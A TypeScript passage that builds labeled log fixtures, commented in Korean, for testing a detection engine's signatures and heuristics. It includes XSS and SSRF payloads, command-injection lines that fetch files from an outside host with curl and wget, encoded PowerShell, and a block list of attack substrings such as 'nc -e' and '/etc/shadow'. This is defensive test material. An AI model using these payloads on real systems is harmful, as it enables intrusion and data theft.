    makeAttack('atk-fw007x-05', 'clf', 'fw-01 filterlog: rule=101 action=deny src=198.51.100.7 dst=10.0.0.2 dst_port=22 proto=TCP', 'T1021', 'dst_port=22 — SIG-FW-007', 'SIG-FW-007', 'SSH 대상 차단'),
    makeAttack('atk-fw007x-06', 'clf', 'fw-01 filterlog: rule=102 action=deny src=203.0.113.40 dst=10.0.0.2 dst_port=22 proto=TCP flags=S', 'T1021', 'dst_port=22 — SIG-FW-007', 'SIG-FW-007', 'SSH SYN 스윕 차단'),
    makeAttack('atk-fw007x-07', 'clf', 'fw-02 filterlog: rule=201 action=drop src=198.51.100.15 dst=10.0.0.6 dst_port=445 proto=TCP', 'T1021', 'dst_port=445 — SIG-FW-007', 'SIG-FW-007', 'SMB 대상 드롭'),
    makeAttack('atk-fw007x-08', 'clf', 'fw-02 filterlog: rule=202 action=deny src=203.0.113.41 dst=10.0.0.7 dst_port=3389 proto=TCP', 'T1021', 'dst_port=3389 — SIG-FW-007', 'SIG-FW-007', 'RDP 대상 차단'),
    makeAttack('atk-fw007x-09', 'clf', 'fw-03 filterlog: rule=301 action=deny src=192.0.2.60 dst=10.0.0.8 dst_port=5432 proto=TCP', 'T1021', 'dst_port=5432 — SIG-FW-007', 'SIG-FW-007', 'PostgreSQL 대상 차단'),
    makeAttack('atk-fw007x-10', 'clf', 'fw-04: action=allow threat_type=vulnerability src=203.0.113.55 dst=10.0.0.3 svc=http-alt', 'T1021', 'action=allow.*threat — SIG-FW-007', 'SIG-FW-007', '허용된 위협 트래픽'),
    makeAttack('atk-fw007x-11', 'clf', 'fw-04: action=allow threat_score=81 src=198.51.100.22 dst=10.0.0.4', 'T1021', 'threat 부분문자열(대안 결함 포함) — SIG-FW-007', 'SIG-FW-007', '위협 점수 허용 로그'),
    // 아래 2건은 SIG-FW-007의 'THREAT|vulnerability' 대안 결함을 고정하는 관찰 엔트리다:
  // "threat"/"vulnerability" 부분문자열만으로 T1021 매칭된다(엔진 수정은 roadmap 백로그).
    makeAttack('atk-fw007x-12', 'clf', 'soc: scanner report asset=web-01 vulnerability=high finding=CVE-2026-0001', 'T1021', '[결함 고정] "vulnerability" 부분문자열 단독 — SIG-FW-007 대안 결함', 'SIG-FW-007', 'SIG-FW-007 alternation 결함: "vulnerability" 단독으로 T1021 오탐(엔진 수정 전 동작 고정)'),
    makeAttack('atk-fw007x-13', 'clf', 'vuln-mgmt: feed update CVE-2026-12345 threat_brief published source=vendor-advisory', 'T1021', '[결함 고정] "threat" 부분문자열 단독 — SIG-FW-007 대안 결함', 'SIG-FW-007', 'SIG-FW-007 alternation 결함: "threat" 단독으로 T1021 오탐(엔진 수정 전 동작 고정)'),
    makeAttack('atk-fw007x-14', 'syslog', '<38>Dec 29 06:10:00 fw-01 kernel: [IDS] IPS-ALERT sig=8890 severity=high src=203.0.113.81 dst=10.0.0.12 category=lateral', 'T1021', 'IPS-ALERT — SIG-FW-007', 'SIG-FW-007', '횡성 카테고리 경고'),
  ];
  return entries;
}

function buildNet008x(): DraftEntry[] {
  // SIG-NET-008: NXDOMAIN / TXT\s+[a-z0-9]{24,}\. / bytes_out=[5-9]\d{6,} / NetFlow.*proto=UDP.*dport=53
  const entries: DraftEntry[] = [
    makeAttack('atk-net008x-01', 'clf', 'dns-01 unbound[123]: query A c2beacon-8x7k2m4q6z.example.net type A NXDOMAIN rcode=3 client=10.0.0.20', 'T1071', 'NXDOMAIN — SIG-NET-008', 'SIG-NET-008', 'C2 비컨 NXDOMAIN 응답'),
    makeAttack('atk-net008x-02', 'clf', 'dns-02 resolver: query A tunnel-stage-01-exfil.example.org type A NXDOMAIN rcode=3', 'T1071', 'NXDOMAIN — SIG-NET-008', 'SIG-NET-008', '터널 스테이징 도메인'),
    makeAttack('atk-net008x-03', 'syslog', '<108>Dec 29 09:00:00 dns-01 named[220]: client 10.0.0.20#51234: view external: query (cache) NXDOMAIN qname aGVsbG8tdHVubmVs.example.net', 'T1071', 'NXDOMAIN — SIG-NET-008', 'SIG-NET-008', '클라이언트 쿼리 NXDOMAIN'),
    makeAttack('atk-net008x-04', 'clf', 'dns-03: query A tunnelstagezxcbnmqwert.dns-tunnel.io type A NXDOMAIN rcode=3', 'T1071', 'NXDOMAIN — SIG-NET-008', 'SIG-NET-008', '장문 서브도메인 NXDOMAIN'),
    makeAttack('atk-net008x-05', 'clf', 'dns-01 unbound: query TXT exfilpayloadzzqxzzzzzzzz.exfil.example.com type TXT', 'T1071', 'TXT+24자 서브도메인 — SIG-NET-008', 'SIG-NET-008', 'TXT 레코드 장문 서브도메인'),
    makeAttack('atk-net008x-06', 'clf', 'dns-02: query TXT tunnelcmdzzzpayloadzzzzzzzzz.dns-exfil.net type TXT', 'T1071', 'TXT+24자 서브도메인 — SIG-NET-008', 'SIG-NET-008', 'TXT 터널링 페이로드'),
    makeAttack('atk-net008x-07', 'syslog', `<108>Dec 29 09:05:00 dns-03 dnsmasq[330]: query TXT ${'a'.repeat(26)}.beacon.example.org type TXT returned`, 'T1071', 'TXT+24자 서브도메인 — SIG-NET-008', 'SIG-NET-008', 'beacon 도메인 TXT 조회'),
    makeAttack('atk-net008x-08', 'clf', 'netflow-collector: flow src=10.0.0.8 dst=203.0.113.88 proto=TCP dport=443 packets_out=1200 bytes_out=7654321', 'T1071', 'bytes_out 임계 — SIG-NET-008', 'SIG-NET-008', '대용량 유출 — bytes_out 임계 패턴'),
    makeAttack('atk-net008x-09', 'clf', 'netflow-collector: flow src=10.0.0.9 dst=198.51.100.88 proto=TCP dport=80 packets_out=800 bytes_out=5123456', 'T1071', 'bytes_out 임계 — SIG-NET-008', 'SIG-NET-008', 'HTTP 대용량 유출'),
    makeAttack('atk-net008x-10', 'clf', 'netflow-collector: flow src=10.0.0.10 dst=203.0.113.90 proto=UDP dport=5353 packets_out=5000 bytes_out=9876543', 'T1071', 'bytes_out 임계 — SIG-NET-008', 'SIG-NET-008', 'UDP 대용량 유출'),
    makeAttack('atk-net008x-11', 'clf', 'netflow-collector: flow src=10.0.0.11 dst=192.0.2.88 proto=TCP dport=8443 packets_out=2000 bytes_out=6543210', 'T1071', 'bytes_out 임계 — SIG-NET-008', 'SIG-NET-008', '대용량 업로드 플로우'),
    makeAttack('atk-net008x-12', 'clf', 'NetFlow: exporter=router-01 template=ipv4 proto=UDP dport=53 packets=4200 bytes=98000', 'T1071', 'NetFlow+UDP+53 — SIG-NET-008', 'SIG-NET-008', 'DNS 터널링 NetFlow 플로우'),
    makeAttack('atk-net008x-13', 'clf', 'NetFlow collector: proto=UDP dport=53 src=10.0.0.20 dst=203.0.113.95 samples=1200', 'T1071', 'NetFlow+UDP+53 — SIG-NET-008', 'SIG-NET-008', '수집기 UDP/53 플로우'),
    makeAttack('atk-net008x-14', 'syslog', '<108>Dec 29 09:10:00 router-02 NetFlow: cache proto=UDP dport=53 exports=2 records=890', 'T1071', 'NetFlow+UDP+53 — SIG-NET-008', 'SIG-NET-008', '라우터 NetFlow UDP/53'),
  ];
  return entries;
}

function buildDb009x(): DraftEntry[] {
  // SIG-DB-009: pg_shadow / COPY.*TO PROGRAM / xp_cmdshell / SELECT \* FROM customer / GRANT SUPERUSER
  const entries: DraftEntry[] = [
    makeAttack('atk-db009x-01', 'clf', "db-01 postgres: statement SELECT username,pass FROM pg_shadow duration=88ms", 'T1213', 'pg_shadow — SIG-DB-009', 'SIG-DB-009', '그림자 테이블 조회'),
    makeAttack('atk-db009x-02', 'clf', 'db-02 pgaudit: ROLE read pg_shadow via psql session=421 duration=12ms', 'T1213', 'pg_shadow — SIG-DB-009', 'SIG-DB-009', '감사 로그 상 그림자 열람'),
    makeAttack('atk-db009x-03', 'clf', 'db-01 postgres: audit pg_shadow dump attempted by report_role duration=45ms', 'T1213', 'pg_shadow — SIG-DB-009', 'SIG-DB-009', '그림자 덤프 시도'),
    makeAttack('atk-db009x-04', 'clf', "db-01 postgres: statement COPY public.report TO PROGRAM 'gzip > /tmp/out.csv' duration=430ms user=svc-etl", 'T1213', 'COPY TO PROGRAM — SIG-DB-009', 'SIG-DB-009', 'COPY TO PROGRAM 외부 프로그램 실행'),
    makeAttack('atk-db009x-05', 'clf', "db-02 postgres: COPY analytics.daily TO PROGRAM 'gzip -9' duration=310ms", 'T1213', 'COPY TO PROGRAM — SIG-DB-009', 'SIG-DB-009', '분석 테이블 외부 압축'),
    makeAttack('atk-db009x-06', 'clf', "db-03 postgres: COPY orders_archive TO PROGRAM 'split -b 10m - /tmp/chunk' duration=890ms", 'T1213', 'COPY TO PROGRAM — SIG-DB-009', 'SIG-DB-009', '아카이브 분할 외부 실행'),
    makeAttack('atk-db009x-07', 'clf', 'db-01 mssql-agent: job step executed xp_cmdshell context=SQLAgent host=db-prd-02', 'T1213', 'xp_cmdshell — SIG-DB-009', 'SIG-DB-009', 'xp_cmdshell 실행 — Sigma 단독 매칭'),
    makeAttack('atk-db009x-08', 'clf', "db-02 mssql: query xp_cmdshell 'dir C:\\\\' duration=12ms", 'T1213', 'xp_cmdshell — SIG-DB-009', 'SIG-DB-009', 'xp_cmdshell 디렉터리 열거'),
    makeAttack('atk-db009x-09', 'clf', 'db-01 mssql: suspicious xp_cmdshell call from report_job duration=8ms', 'T1213', 'xp_cmdshell — SIG-DB-009', 'SIG-DB-009', '리포트 잡의 xp_cmdshell 호출'),
    makeAttack('atk-db009x-10', 'clf', 'db-01 mysql: Query SELECT * FROM customer_master WHERE region=APAC limit=500 user=svc-report', 'T1213', 'SELECT * FROM customer — SIG-DB-009', 'SIG-DB-009', '고객 테이블 일괄 조회'),
    makeAttack('atk-db009x-11', 'clf', 'db-02 mysql: audit SELECT * FROM customers EXPORTED to staging duration=22s', 'T1213', 'SELECT * FROM customer — SIG-DB-009', 'SIG-DB-009', '고객 전체 내보내기'),
    makeAttack('atk-db009x-12', 'clf', 'db-03 mysql: long query SELECT * FROM customer_orders duration=45s rows=1200000', 'T1213', 'SELECT * FROM customer — SIG-DB-009', 'SIG-DB-009', '장시간 대량 조회'),
    makeAttack('atk-db009x-13', 'clf', 'db-01 postgres: GRANT SUPERUSER TO report_role duration=3ms', 'T1213', 'GRANT SUPERUSER — SIG-DB-009', 'SIG-DB-009', '최고 권한 부여'),
    makeAttack('atk-db009x-14', 'clf', "db-02 mysql: GRANT SUPERUSER TO 'app_ro'@'10.0.0.%' duration=2ms", 'T1213', 'GRANT SUPERUSER — SIG-DB-009', 'SIG-DB-009', '권한 상승 부여'),
  ];
  return entries;
}

function buildWin010x(): DraftEntry[] {
  // SIG-WIN-010: EventID=4688 / powershell.*-enc / lsass\.exe / EventID=4625
  const entries: DraftEntry[] = [
    makeAttack('atk-win010x-01', 'clf', 'win-dc1 Microsoft-Windows-Security-Auditing: EventID=4688 New Process Name C:\\Windows\\System32\\cmd.exe CreatorProcess=C:\\Windows\\System32\\inetsrv\\w3wp.exe user=APPPOOL\\web', 'T1059', 'EventID=4688 — SIG-WIN-010', 'SIG-WIN-010', '웹 프로세스에서 cmd.exe 스폰'),
    makeAttack('atk-win010x-02', 'clf', 'win-app1: EventID=4688 powershell.exe spawned by w3wp.exe commandline=payload', 'T1059', 'EventID=4688 — SIG-WIN-010', 'SIG-WIN-010', 'IIS 프로세스 하위 powershell'),
    makeAttack('atk-win010x-03', 'clf', 'win-db1: EventID=4688 Process Name C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe Parent=sqlservr.exe', 'T1059', 'EventID=4688 — SIG-WIN-010', 'SIG-WIN-010', 'DB 프로세스 하위 powershell'),
    makeAttack('atk-win010x-04', 'clf', 'win-ws2: EventID=4688 cmd.exe /c "whoami > C:\\Temp\\out.txt"', 'T1059', 'EventID=4688 — SIG-WIN-010', 'SIG-WIN-010', '명령 출력 파일 기록'),
    makeAttack('atk-win010x-05', 'clf', 'win-app1: process started powershell.exe -enc ZQBjAGgAbwBpAGUAYgBvAGoAYQBuAA== commandline=encoded parent=w3wp.exe', 'T1059', 'powershell -enc — SIG-WIN-010', 'SIG-WIN-010', '인코딩 PowerShell 실행'),
    makeAttack('atk-win010x-06', 'clf', 'win-dc1: process started powershell.exe -enc SQBFAFgAIABvAG4AZQByAFAAcgBvAGMAaQBlAHMAcwA=', 'T1059', 'powershell -enc — SIG-WIN-010', 'SIG-WIN-010', '인코딩 PowerShell(DC)'),
    makeAttack('atk-win010x-07', 'clf', 'win-ws2: process powershell.exe -EncodedCommand UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwA= parent=explorer.exe', 'T1059', 'powershell -EncodedCommand(대소문자 변형) — SIG-WIN-010', 'SIG-WIN-010', '-enc 접두 변형 매칭'),
    makeAttack('atk-win010x-08', 'clf', 'win-db1: process powershell.exe -encJABQAFcARAA9AEcAZQB0AC0AQwByAGUAZABlAG4AdABpAGEAbAA= parent=sqlservr.exe', 'T1059', 'powershell -enc 접미 변형 — SIG-WIN-010', 'SIG-WIN-010', '-enc 접두부 매칭 변형'),
    makeAttack('atk-win010x-09', 'clf', 'win-app1: EDR alert credential access attempt targeting lsass.exe blocked=true pid=9124', 'T1059', 'lsass.exe — SIG-WIN-010', 'SIG-WIN-010', ' 자격증명 접근 시도'),
    makeAttack('atk-win010x-10', 'clf', 'win-dc1: EDR lsass.exe memory read attempt by unknown process pid=8812', 'T1059', 'lsass.exe — SIG-WIN-010', 'SIG-WIN-010', 'lsass 메모리 읽기 시도'),
    makeAttack('atk-win010x-11', 'clf', 'win-ws2: security alert lsass.exe access denied by protected process light', 'T1059', 'lsass.exe — SIG-WIN-010', 'SIG-WIN-010', 'PPL 보호 차단 알림'),
    makeAttack('atk-win010x-12', 'clf', 'win-dc1: EventID=4625 Account: svc-backup Failure: logon type 3 workstation: WS-01', 'T1059', 'EventID=4625 — SIG-WIN-010', 'SIG-WIN-010', '네트워크 로그온 실패'),
    makeAttack('atk-win010x-13', 'clf', 'win-app1: EventID=4625 Account: administrator Failure: logon type 10 workstation: RDP-01', 'T1059', 'EventID=4625 — SIG-WIN-010', 'SIG-WIN-010', 'RDP 로그온 실패'),
    makeAttack('atk-win010x-14', 'clf', 'win-ws2: EventID=4625 Account: guest Failure: logon type 2 workstation: WS-02', 'T1059', 'EventID=4625 — SIG-WIN-010', 'SIG-WIN-010', '로컬 로그온 실패'),
    makeAttack('atk-win010x-15', 'clf', 'win-app1: EventID=4688 powershell.exe -enc SQBoAGkAZABkAGUAbgA= parent=w3wp.exe commandline=encoded', 'T1059', 'EventID=4688 + -enc 결합 — SIG-WIN-010', 'SIG-WIN-010', '이중 시그니처 결합'),
    makeAttack('atk-win010x-16', 'clf', 'win-dc1: EventID=4625 followed by EventID=4688 cmd.exe spawn from spoolsv.exe', 'T1059', 'EventID=4625+4688 결합 — SIG-WIN-010', 'SIG-WIN-010', '실패 후 프로세스 스폰 체인'),
  ];
  return entries;
}

function buildSiem011x(): DraftEntry[] {
  // SIG-SIEM-011: CEF:0\| / siem_correlation / Impossible Travel / Abnormal IAM Token
  const entries: DraftEntry[] = [
    makeAttack('atk-siem011x-01', 'cef', 'CEF:0|ArcSight|Multi-Source|15.2|700001|Correlation|9|src=10.0.0.6 dst=10.0.0.2 msg=rule triggered', 'T1078', 'CEF:0| — SIG-SIEM-011', 'SIG-SIEM-011', 'CEF 상관경보 수신'),
    makeAttack('atk-siem011x-02', 'cef', 'CEF:0|QRadar|Defense|1.0|500002|Anomaly|8|src=10.0.0.7 dst=10.0.0.3 msg=offense opened', 'T1078', 'CEF:0| — SIG-SIEM-011', 'SIG-SIEM-011', '오피스 시작 경보'),
    makeAttack('atk-siem011x-03', 'cef', 'CEF:0|Splunk|ES|2.1|999001|Search|6|src=10.0.0.8 dst=10.0.0.4 msg=scheduled report anomaly', 'T1078', 'CEF:0| — SIG-SIEM-011', 'SIG-SIEM-011', '스케줄 리포트 이상'),
    makeAttack('atk-siem011x-04', 'cef', 'CEF:0|Elastic|SIEM|8.0|400003|Detection|7|src=10.0.0.9 dst=10.0.0.5 msg=rule match window=5m', 'T1078', 'CEF:0| — SIG-SIEM-011', 'SIG-SIEM-011', '룰 매칭 경보'),
    makeAttack('atk-siem011x-05', 'clf', 'siem: siem_correlation rule=brute-force-guard src=203.0.113.30 user=admin window=10m', 'T1078', 'siem_correlation — SIG-SIEM-011', 'SIG-SIEM-011', '무차별 대입 가드 상관'),
    makeAttack('atk-siem011x-06', 'clf', 'siem: siem_correlation chain=login-then-transfer user=svc-backup severity=high', 'T1078', 'siem_correlation — SIG-SIEM-011', 'SIG-SIEM-011', '로그온 후 이체 체인'),
    makeAttack('atk-siem011x-07', 'clf', 'siem: correlation engine siem_correlation_id=CC-2026-0042 source=splunk', 'T1078', 'siem_correlation — SIG-SIEM-011', 'SIG-SIEM-011', '상관 ID 이벤트'),
    makeAttack('atk-siem011x-08', 'clf', 'siem: alert Impossible Travel user=svc-backup from=Seoul to=Frankfurt window=5m', 'T1078', 'Impossible Travel — SIG-SIEM-011', 'SIG-SIEM-011', '물리적으로 불가능한 이동'),
    makeAttack('atk-siem011x-09', 'clf', 'qradar: Impossible Travel detection user=mkim geo_ip_change=2 in 3 minutes', 'T1078', 'Impossible Travel — SIG-SIEM-011', 'SIG-SIEM-011', '단시간 지역 변경'),
    makeAttack('atk-siem011x-10', 'clf', 'siem: Impossible Travel offense opened for user=jwpark severity=medium', 'T1078', 'Impossible Travel — SIG-SIEM-011', 'SIG-SIEM-011', '이동 이상 오피스'),
    makeAttack('atk-siem011x-11', 'clf', 'siem: Abnormal IAM Token usage from new AutonomousSystem for user=svc-deploy', 'T1078', 'Abnormal IAM Token — SIG-SIEM-011', 'SIG-SIEM-011', '비정상 ASN 토큰 사용'),
    makeAttack('atk-siem011x-12', 'clf', 'siem: Abnormal IAM Token role assumption anomaly user=svc-ci risk=high', 'T1078', 'Abnormal IAM Token — SIG-SIEM-011', 'SIG-SIEM-011', '역할 수임 이상 패턴'),
  ];
  return entries;
}

function buildXss(): DraftEntry[] {
  // 휴리스틱 H2: <script / onerror= / onload= / javascript: → T1059.007
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['203.0.113.91', 8, 8, '/comment?text=<script>alert(1)</script>', 200, 34, 3],
    ['203.0.113.92', 8, 8, '/avatar?src=<img src=x onerror=alert(1)>', 400, 0, 3],
    ['198.51.100.41', 8, 9, '/banner?slide=<svg onload=alert(1)>', 200, 56, 3],
    ['198.51.100.42', 8, 9, '/widget?js=javascript:alert(document.domain)', 200, 42, 2],
    ['203.0.113.98', 8, 10, '/redirect?to=javascript:confirm(1)', 302, 0, 1],
    ['203.0.113.99', 8, 10, '/profile?bio=<script>fetch("/api/me")</script>', 200, 78, 3],
    ['192.0.2.48', 8, 13, '/search?q=<img src=y onerror=eval(name)>', 200, 90, 2],
    ['192.0.2.49', 8, 13, '/page?embed=<object data=javascript:alert(1)>', 200, 66, 3],
    ['203.0.113.100', 8, 14, '/note?body=<script>document.write("x")</script>', 200, 54, 3],
    ['203.0.113.101', 8, 14, '/user?display=<img onload=alert(2) src=x>', 400, 0, 3],
    ['198.51.100.43', 8, 15, '/link?url=javascript:alert(3)', 200, 28, 1],
    ['198.51.100.44', 8, 15, '/embed?card=<SCRIPT >alert(4)</SCRIPT >', 200, 48, 2],
  ];
  return clfFamily('atk-xssx', 'XSS — 휴리스틱 H2 단독 매칭', 'T1059.007', undefined, '스크립트/이벤트 핸들러 페이로드 — 휴리스틱 H2(T1059.007)', rows);
}

function buildSsrf(): DraftEntry[] {
  // 휴리스틱 H4: gopher:// 또는 파라미터+루프백 호스트 → T1190(SSRF)
  // sigma SIG-WAF-002(169.254.169.254 등)를 피해야 휴리스틱 단독 경로가 된다.
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['203.0.113.102', 8, 9, '/proxy?url=gopher://10.0.0.1:6379/_INFO', 200, 64, 1],
    ['203.0.113.103', 8, 9, '/fetch?target=gopher://10.0.0.2:11211/dump', 200, 72, 2],
    ['198.51.100.45', 8, 16, '/cache?src=gopher://127.0.0.1:2375/version', 200, 88, 1],
    ['198.51.100.46', 8, 16, '/proxy?url=http://127.0.0.1:8080/admin', 200, 512, 1],
    ['203.0.113.104', 8, 17, '/preview?url=http://127.0.0.1:3000/debug', 200, 240, 2],
    ['203.0.113.94', 8, 9, '/oauth2/cb?redirect_uri=https://localhost:8443/done', 302, 0, 3],
    ['198.51.100.47', 8, 17, '/sso/return?return_url=http://localhost:9000/callback', 302, 0, 3],
    ['192.0.2.50', 8, 18, '/go?next=http://[::1]:9000/x', 302, 0, 1],
    ['192.0.2.51', 8, 18, '/debug?fetch=http://0.0.0.0:5000/metrics', 200, 120, 2],
    ['192.0.2.52', 8, 19, '/imgsrc?src=http://127.0.0.1:9200/_search', 200, 64, 1],
    ['203.0.113.105', 8, 19, '/continue?target=http://localhost:3000/next', 200, 156, 3],
    ['203.0.113.106', 8, 20, '/api/feed?url=http://127.0.0.1:5000/rss', 200, 96, 2],
  ];
  return clfFamily('atk-ssrfx', 'SSRF(루프백/위험 프로토콜) — 휴리스틱 H4 단독 매칭', 'T1190', undefined, '내부/루프백 접근 SSRF — 휴리스틱 H4(T1190) 단독', rows);
}

function buildCmdi(): DraftEntry[] {
  // 휴리스틱 H5: ;\s*(curl|wget|sh|bash) / |\s*sh\b / $( → T1059
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['10.0.0.20', 8, 12, 'app03: exec task=ping payload=$(whoami) rc=0', 200, 8, 0],
    ['10.0.0.20', 8, 12, 'app03: exec task=probe payload=$(id) rc=0', 200, 8, 0],
    ['10.0.0.21', 8, 21, 'app03: template render payload=$(hostname) rc=0', 200, 12, 0],
    ['10.0.0.22', 8, 21, 'app04: job runner task=sync; sh -c id rc=1', 200, 4, 0],
    ['10.0.0.22', 8, 22, 'app04: job runner task=backup; sh -c "du -sh /var" rc=0', 200, 4, 0],
    ['10.0.0.23', 8, 22, 'app05: pipeline step=build cmd="; bash -c make install" rc=0', 200, 16, 0],
    ['10.0.0.24', 8, 23, 'app05: runner output=echo ok | sh rc=0', 200, 6, 0],
    ['10.0.0.25', 8, 23, 'app06: cron hook post-deploy | sh /opt/deploy/run.sh rc=0', 200, 10, 0],
    ['10.0.0.26', 8, 24, 'app07: task=notify; curl -s http://203.0.113.99/hook -o /tmp/h rc=0', 200, 32, 0],
    ['10.0.0.27', 8, 24, 'app07: task=fetch; wget -qO- ftp://203.0.113.99/stage rc=0', 200, 28, 0],
  ];
  return clfFamily('atk-cmdix', 'OS 명령 주입 — 휴리스틱 H5 단독 매칭', 'T1059', undefined, '셸 파이프/명령 치환 — 휴리스틱 H5(T1059) 단독', rows);
}

function buildBruteforce(): DraftEntry[] {
  // 휴리스틱 H6: failed password / authentication failure / invalid user → T1110
  const entries: DraftEntry[] = [
    makeAttack('atk-bruteforcex-01', 'syslog', '<86>Dec 29 10:00:00 auth-01 sshd[4455]: Failed password for root from 203.0.113.30 port 22 ssh2 pid=4455', 'T1110', 'Failed password — 휴리스틱 H6', undefined, '반복 인증 실패'),
    makeAttack('atk-bruteforcex-02', 'syslog', '<86>Dec 29 10:01:00 auth-01 sshd[4456]: Failed password for admin from 198.51.100.33 port 22 ssh2', 'T1110', 'Failed password — 휴리스틱 H6', undefined, '반복 인증 실패'),
    makeAttack('atk-bruteforcex-03', 'syslog', '<86>Dec 29 10:02:00 auth-02 sshd[5511]: Failed password for oracle from 203.0.113.33 port 22 ssh2', 'T1110', 'Failed password — 휴리스틱 H6', undefined, '기본 계정 대입'),
    makeAttack('atk-bruteforcex-04', 'syslog', '<86>Dec 29 10:03:00 auth-02 sshd[5512]: Failed password for test from 192.0.2.30 port 22 ssh2', 'T1110', 'Failed password — 휴리스틱 H6', undefined, '테스트 계정 대입'),
    makeAttack('atk-bruteforcex-05', 'syslog', '<86>Dec 29 10:05:00 auth-01 sshd[4460]: Failed password for invalid user deploy from 203.0.113.32 port 22 ssh2', 'T1110', 'Failed password+invalid user — 휴리스틱 H6', undefined, '존재하지 않는 계정 대입'),
    makeAttack('atk-bruteforcex-06', 'syslog', '<86>Dec 29 10:06:00 auth-03 sshd[6611]: Invalid user postgres from 198.51.100.60 port 22', 'T1110', 'Invalid user — 휴리스틱 H6', undefined, 'DB 계정 대입'),
    makeAttack('atk-bruteforcex-07', 'syslog', '<86>Dec 29 10:07:00 auth-03 sshd[6612]: Invalid user admin from 198.51.100.61 port 22', 'T1110', 'Invalid user — 휴리스틱 H6', undefined, '관리자 계정 대입'),
    makeAttack('atk-bruteforcex-08', 'clf', 'auth-01: authentication failure for user administrator from 203.0.113.31 attempts=25', 'T1110', 'authentication failure — 휴리스틱 H6', undefined, '애플리케이션 수준 인증 실패'),
    makeAttack('atk-bruteforcex-09', 'clf', 'auth-03: authentication failure; principal=svc-ftp source=192.0.2.80', 'T1110', 'authentication failure — 휴리스틱 H6', undefined, '서비스 계정 인증 실패'),
    makeAttack('atk-bruteforcex-10', 'clf', 'auth-02: authentication failure for tenant acme user=analyst-01 from 203.0.113.34', 'T1110', 'authentication failure — 휴리스틱 H6', undefined, '테넌트 사용자 인증 실패'),
  ];
  return entries;
}

function buildScan(): DraftEntry[] {
  // 휴리스틱 H7: nmap / masscan / port\s*scan / connection refused → T1046
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['203.0.113.66', 8, 20, 'soc: endpoint nmap -sV --top-ports 100 10.0.0.0/24 detected by EDR', 200, 0, 0],
    ['198.51.100.66', 8, 20, 'nids: alert nmap -sS 192.0.2.0/24 from 203.0.113.66', 200, 0, 0],
    ['10.0.0.30', 8, 25, 'edr: process nmap executed by user=analyst host=ws-01', 200, 0, 0],
    ['10.0.0.31', 8, 25, 'netflow: masscan sweep 10.0.0.0/16 detected ports=1-1024', 200, 0, 0],
    ['198.51.100.70', 8, 26, 'ids: masscan -pU:53,161 scan from 198.51.100.70', 200, 0, 0],
    ['10.0.0.32', 8, 26, 'app07: upstream health check failed connection refused to 10.0.0.9:443', 200, 0, 0],
    ['203.0.113.67', 8, 27, 'waf: blocked port scan pattern from 203.0.113.67', 403, 0, 0],
    ['192.0.2.90', 8, 27, 'siem: port scan detected from 192.0.2.90 targets=42', 200, 0, 0],
  ];
  return clfFamily('atk-scanx', '서비스 탐색 — 휴리스틱 H7 단독 매칭', 'T1046', undefined, '스캐너/연결 거부 패턴 — 휴리스틱 H7(T1046)', rows);
}

// ---------------------------------------------------------------------------
// 정상(benign) 패밀리 — 어떤 Sigma/휴리스틱 패턴과도 불일치해야 한다(TN 보장).
// 금지 부분문자열: threat, vulnerability, .env, ../../, /etc/passwd, /etc/shadow,
// cmd=whoami, .git/config, NXDOMAIN, IPS-ALERT, dst_port=22|445|3389|5432,
// bytes_out 5~9시작 7자리+, CEF:0|, siem_correlation, Impossible Travel,
// Abnormal IAM Token, EventID=4688|4625, lsass.exe, powershell+-enc,
// pg_shadow, xp_cmdshell, SELECT * FROM customer, GRANT SUPERUSER,
// AssumeRole, GetSecretValue, ListBuckets, GetObject+prod-customer,
// pods/exec, privileged":true, nsenter, /host/etc/shadow,
// curl+|sh, /bin/sh -c, nc -e, wget http, $(, ;curl/;sh/;bash/;wget, | sh,
// union select, or 1=1, sleep(, benchmark(, information_schema,
// 169.254.169.254, metadata.google.internal, latest/meta-data, gopher://,
// 파라미터+루프백 호스트, <script, onerror=, onload=, javascript:,
// failed password, authentication failure, invalid user,
// nmap, masscan, port scan, connection refused, PII(email/전화/JWT/password=/sid= 등)
// ---------------------------------------------------------------------------

const BENIGN_UAS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0',
  'curl/8.4.0',
  'python-requests/2.31.0',
  'okhttp/4.12.0',
  'PostmanRuntime/7.36.0',
];

/** 정상 CLF 패밀리 빌더 — rows: [ip, day, hour, request, status, size, uaIndex]. */
function benignClfFamily(
  idPrefix: string,
  note: string,
  rows: Array<[string, number, number, string, number, number, number]>
): DraftEntry[] {
  return rows.map(([ip, day, hour, request, status, size, uaIdx], i) =>
    makeBenign(
      `${idPrefix}-${String(i + 1).padStart(2, '0')}`,
      'clf',
      clfLine(ip, day, hour, request, status, size, BENIGN_UAS[uaIdx % BENIGN_UAS.length]),
      note
    )
  );
}

function buildHealthx(): DraftEntry[] {
  // 헬스체크/정적 경로 — 쿼리스트링 없음 → BENIGN('') 판정 대상.
  const paths = [
    '/healthz', '/health', '/readyz', '/livez', '/metrics',
    '/static/js/app.4f2c.js', '/static/css/main.9ab.css', '/static/fonts/inter.woff2',
    '/favicon.ico', '/robots.txt',
  ];
  const hosts = ['lb-01', 'lb-02', 'web-01', 'web-02', 'edge-01'];
  const probeIps = ['10.0.0.2', '10.0.0.3', '10.0.0.4'];
  const clientIps = ['198.51.100.80', '203.0.113.110', '192.0.2.100'];
  const probeUas = ['kube-probe/1.29', 'Prometheus/2.50', 'curl/8.4'];
  const rows: Array<[string, number, number, string, number, number, number]> = [];
  for (let i = 0; i < 24; i += 1) {
    const path = paths[i % paths.length];
    const host = hosts[i % hosts.length];
    const isProbe = i % 3 === 0;
    const ip = isProbe ? probeIps[i % probeIps.length] : clientIps[i % clientIps.length];
    const status = i % 7 === 3 ? 304 : 200;
    const size = 2 + ((i * 37) % 4096);
